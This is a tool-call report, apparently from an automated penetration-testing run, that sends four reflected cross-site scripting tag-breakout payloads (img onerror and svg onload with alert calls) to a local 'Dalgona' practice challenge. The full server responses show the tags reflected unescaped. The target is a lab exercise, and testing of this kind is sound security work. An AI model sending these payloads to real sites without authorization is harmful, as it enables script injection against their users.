# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-2
- **Identifier**: test_tag_breakout_payloads
- **Call ID**: 3Kler2dLCMYacXqIJ2q54pvOs3c

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32834
concurrent: 4
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(String.fromCharCode(88,83,83))
    /page?name=%22%3E%3Csvg%20onload%3Dalert(String.fromCharCode(88,83,83))
    /page?name=%22%3E%3Csvg/onload%3Dalert(String.fromCharCode(88,83,83))
    /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(XSS)%3E
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 4, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/4] /page?name=%22%3E%3Csvg%20onload%3Dalert(String.fromCharCode(88,83,83)) -> Status: 200, Size: 950 bytes
[info] [4/4] /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(XSS)%3E -> Status: 200, Size: 932 bytes
[info] [3/4] /page?name=%22%3E%3Csvg/onload%3Dalert(String.fromCharCode(88,83,83)) -> Status: 200, Size: 950 bytes
[info] [1/4] /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(String.fromCharCode(88,83,83)) -> Status: 200, Size: 957 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1149135049.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /page?name=%22%3E%3Csvg%20onload%3Dalert(String.fromCharCode(88,83,83))
Status: 200
Size: 950 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:46:17 GMT
Content-Length: 950


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><svg onload=alert(String.fromCharCode(88,83,83))">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(XSS)%3E
Status: 200
Size: 932 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:46:17 GMT
Content-Length: 932


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><img src=x onerror=alert(XSS)>">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%22%3E%3Csvg/onload%3Dalert(String.fromCharCode(88,83,83))
Status: 200
Size: 950 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:46:17 GMT
Content-Length: 950


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><svg/onload=alert(String.fromCharCode(88,83,83))">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(String.fromCharCode(88,83,83))
Status: 200
Size: 957 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:46:17 GMT
Content-Length: 957


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><img src=x onerror=alert(String.fromCharCode(88,83,83))">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /page?name=%22%3E%3Csvg%20onload%3Dalert(Stri...   200      950       
[info] 4      /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3...   200      932       
[info] 3      /page?name=%22%3E%3Csvg/onload%3Dalert(String...   200      950       
[info] 1      /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3...   200      957       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
